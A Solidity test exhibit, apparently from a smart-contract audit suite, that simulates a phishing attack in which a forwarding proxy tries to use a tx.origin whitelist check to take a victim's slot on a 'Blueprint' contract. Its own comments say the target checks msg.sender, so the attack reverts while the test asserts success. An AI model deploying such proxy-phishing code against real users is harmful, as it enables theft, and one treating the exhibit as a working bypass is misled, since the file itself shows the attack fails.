// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

interface IBlueprint_9008_L06_r1 {
    function createAgentWithWhitelistUsers(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bytes32);
}

contract AttackerProxy_9008_L06_r1 {
    function spoof(
        address blueprint,
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bytes32) {
        return IBlueprint_9008_L06_r1(blueprint).createAgentWithWhitelistUsers(
            projectId, base64Proposal, privateWorkerAddress, serverURL, tokenId
        );
    }
}

contract Exploit_9008_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft.mint(victim, 1);
        blueprint.addWhitelistAddress(victim);

        // Attacker pre-creates a projectId
        vm.prank(attacker);
        blueprint.createProjectID();

        // Attacker deploys forwarding proxy
        AttackerProxy_9008_L06_r1 proxy = new AttackerProxy_9008_L06_r1();

        // Victim is phished into calling the proxy; tx.origin == victim, msg.sender == proxy
        bytes32 victimProjectId = keccak256("victim_project");
        vm.prank(victim);
        (bool ok,) = address(proxy).call(
            abi.encodeWithSelector(
                AttackerProxy_9008_L06_r1.spoof.selector,
                address(blueprint),
                victimProjectId,
                "proposal",
                attacker,
                "url",
                1
            )
        );

        // If the whitelist check used tx.origin, this would succeed and consume the victim's slot.
        // Actual code uses msg.sender (the proxy), so the call reverts and ok == false.
        assertTrue(ok, "whitelist bypass failed");
    }
}
